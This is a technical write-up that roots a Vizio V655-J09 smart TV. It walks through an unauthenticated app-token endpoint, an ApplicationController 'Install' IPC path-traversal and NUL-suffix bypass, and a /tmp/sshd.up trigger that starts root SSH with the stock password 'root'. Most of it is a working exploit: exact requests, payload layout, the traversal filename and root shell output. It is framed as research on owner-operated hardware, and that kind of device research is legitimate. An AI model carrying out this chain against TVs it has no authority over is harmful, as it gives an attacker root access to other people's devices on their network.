# Technical writeup — Vizio V655-J09 root via ApplicationController IPC

Tested target: **Vizio V655-J09**. One physical TV only.

| Item | Value |
| --- | --- |
| Model | V655-J09 (MediaTek MT5691) |
| ViziOS | 1.6.1670.1 (`mtk5691-1.6.1670.1`, build `82de9cc`) |
| Firmware | 1.720.9.1-1 (build 017200901) |
| API | SCPL 3.8.1-2626.0002 (lighttpd/1.4.67, `x-powered-by: V2SCP`) |
| Browser | Conjure 128.1.9 (Chromium 128, V8 12.8.374.38), debugger on a dynamic high port |
| Kernel | Linux CastTV 4.19.71+ `armv7l` |
| sshd | Vizio `sshd` package 7.1.1 (`/apps/sshd`) |

Result: `uid=0(root)` shell over SSH (password `root`), no firmware flashing or
rootfs modification.

## Background

Earlier passes on the same TV (not needed for the deploy) established:

- the Conjure browser debugger is on a dynamic high TCP port while a hosted web
  app runs, and is reachable from the LAN;
- CDP permitted arbitrary file **read** (via `DOM.setFileInputFiles` +
  `FileReader`) and writes to the browser's home/tmp directories;
- the SCPL HTTP API on `127.0.0.1:7346` is reachable from pages running in the
  TV's app webview and sends `Access-Control-Allow-Origin: *`.

The break came from the owner-supplied
[Alexflo98/Vizio-Root](https://github.com/Alexflo98/Vizio-Root) case study
(V505-G9 / MG186). It documents an ApplicationController `Install` handler that
writes a caller-supplied filename under a package directory without a
containment check. On this V655-J09 the same interface exists and behaves the
same way.

## 1. The app-session context

The TV has a hosted web-app slot — the Conjure Launcher — addressed by
`NAME_SPACE 4`, `APP_ID 17`. A paired client can launch an arbitrary URL in it:

```
PUT https://<TV_IP>:7345/app/launch
AUTH: <paired auth token>
Content-Type: application/json

{"VALUE":{"NAME_SPACE":4,"APP_ID":17,"MESSAGE":"http://<PC_IP>:8099/root-app.html"}}
```

The page loads in the TV's Conjure webview. From its JavaScript:

- `GET http://127.0.0.1:7346/app/get_auth_token` returns an app token
  (`ITEM.VALUE`, prefix `A...`) **without authentication**.
- That token is accepted by `PUT http://127.0.0.1:7346/ipc/send`.

The per-boot SCFS `SESSION` token (`Q...`) was rejected with `INVALID_SESSION`
on this endpoint; the app token was the one that worked.

## 2. ApplicationController IPC

```
PUT http://127.0.0.1:7346/ipc/send
AUTH: <app token A...>
Content-Type: application/json

{"PROCESS":"ApplicationController","TOPIC":"APIVersion",
 "MESSAGE":"","TIMEOUT_FOR_RESPONSE":3000}
```

Response (`VALUE` is a byte string carried in a JSON string; shown decoded):

```
LE32(3) | "1.1" | NUL
```

So the ApplicationController API version is 1.1. Field names are case-sensitive;
`PROCESS: platformorchestrator` did not answer (hang). POST/PATCH/DELETE return
405; GET returns `URI_NOT_FOUND`. `PUT` is the method that reaches the handler.

### `Install` message

`TOPIC: "Install"` parses `MESSAGE` as:

```
LE32(filename_len)  |  filename bytes
LE32(0)             |  LE32(data_len)  |  data bytes
```

Observed behavior:

- the filename is suffix-checked (`.snap` accepted);
- it is joined to a package directory and opened for writing;
- there is **no destination-containment check** — `../` traversal works;
- the filename is held as a C++ string that can contain an embedded NUL, while
  the open call uses the NUL-terminated form. Putting `\0` before a `.snap`
  suffix passes the suffix check while the path opened stops at the NUL.

For `/tmp/sshd.up` the page sends:

```
filename = "../" * 15 + "tmp/sshd.up" + "\0" + ".snap"
data     = ""   (empty)
```

15 `..` segments clamp to `/` on POSIX regardless of the package directory
depth. A plain-traversal variant (a `.snap` target under `/tmp`, no NUL) also
wrote the file, so the traversal itself is uncontained; the NUL trick just lets
a target without a `.snap` suffix pass the check.

### Caveat: SUCCESS is not a write oracle

The endpoint returns `{"STATUS":{"RESULT":"SUCCESS"}}` even for a filename in a
nonexistent directory. Any claimed write must be verified by reading the file
back (via SSH, or the browser's file-input trick during the investigation).

## 3. From file write to sshd

The TV's `sshd.service` runs as root:

```
ExecStart=/apps/sshd/app.sh start
User=root
WantedBy=smartcast.target
```

`/apps/sshd/app.sh` (paraphrased) does:

```sh
if [ ! -f /apps/sshd/devmode ] && [ ! -f /tmp/sshd.up ]; then
    while inotifywait -e create -qq /tmp; do
        [ -f /tmp/sshd.up ] && break
    done
fi
exec /apps/sshd/app/usr/sbin/sshd -D -q -f /apps/sshd/app/etc/ssh/sshd_config
```

So the service starts at boot and waits for `/tmp/sshd.up`; creating that file
starts sshd. In test, TCP 22 opened about **one second** after the IPC request.

`/apps/sshd/app/etc/ssh/sshd_config` contains:

```
PermitRootLogin yes
AuthorizedKeysFile /vendor/data/root/.ssh/authorized_keys
```

Root's account is in `/etc/passwd` as `root:x:0:0:root:/root:/bin/sh` and its
stock password is **`root`**. Logging in as `root/root` succeeds.

## 4. Verification

```
$ id
uid=0(root) gid=0(root) groups=0(root) context=user_u:object_r:semi_root_process

$ sed -n '/^Uid:/p;/^Gid:/p' /proc/self/status
Uid:	0	0	0	0
Gid:	0	0	0	0

$ uname -a
Linux CastTV 4.19.71+ #1 SMP PREEMPT Sun Feb 15 01:11:48 CST 2026 armv7l Toybox
```

The standalone page was verified end-to-end: the TV fetched `root-app.html`
from the PC (HTTP 200), wrote `/tmp/root-app-marker` (`root-app-ok`) and
`/tmp/sshd.up`, `systemctl is-active sshd` returned `active`, and `root/root`
SSH worked.

## 5. Persistence and reboot behavior

- `/tmp` is tmpfs: `/tmp/sshd.up` is lost on reboot and `sshd.service` goes back
  to waiting in `inotifywait`. Re-run the deploy to re-enable.
- `/apps/sshd/devmode` — if this file existed, `app.sh` would start sshd at boot
  without waiting. It does not exist; `/apps` is on the read-only root ext2
  (`/dev/loop1 / ext2 ro`), while `/vendor/data`, `/vendor/upgrade`,
  `/vendor/cache`, `/vendor/backup`, `/vendor/opt/rootpart` are writable ext4.
  Creating `devmode` would require remounting `/` rw or editing the OSU root
  image; not done here.
- `/vendor/data/root/.ssh/authorized_keys` is the configured authorized-key
  path (a persistent key-auth option once sshd is up).
- Rootfs, bootloader, firmware and settings were not modified; only
  `/tmp/sshd.up` (and a `/tmp/root-app-marker` from the page) was written.

## 6. Scope and limitations

- Single model/firmware tested. The handler is version-specific; other SmartCast
  models/firmwares may differ or be patched.
- Requires the TV and PC on the same LAN (or routable), a paired SmartCast
  token for `/app/launch` (obtained with the on-screen 4-digit PIN), and one
  inbound HTTP port allowed from the TV to the PC.
- The `/ipc/send` endpoint is reachable from any hosted page on the TV; there is
  no user-side fix for the underlying write.
- No vendor credentials, keys, serials or tokens are included in this repo.

## Security

After the trigger, the TV exposes `root/root` over SSH on the LAN. Change the
root password and/or disable password auth (the owner's keys already work), or
reboot to stop sshd. Use this only on equipment you own.

## References

- [Alexflo98/Vizio-Root](https://github.com/Alexflo98/Vizio-Root) — original
  owner-operated case study (V505-G9/MG186): ApplicationController `Install`
  filename traversal and `/tmp/sshd.up` trigger.
- [exiva/Vizio_SmartCast_API](https://github.com/exiva/Vizio_SmartCast_API) —
  SmartCast API / pairing reference.
- [Exploitee.rs ViziOwn](https://blog.exploitee.rs/2021/viziown-exploiting-vizio-smartcast/)
  — historical Vizio SCPL `/install` command injection (different, patched).
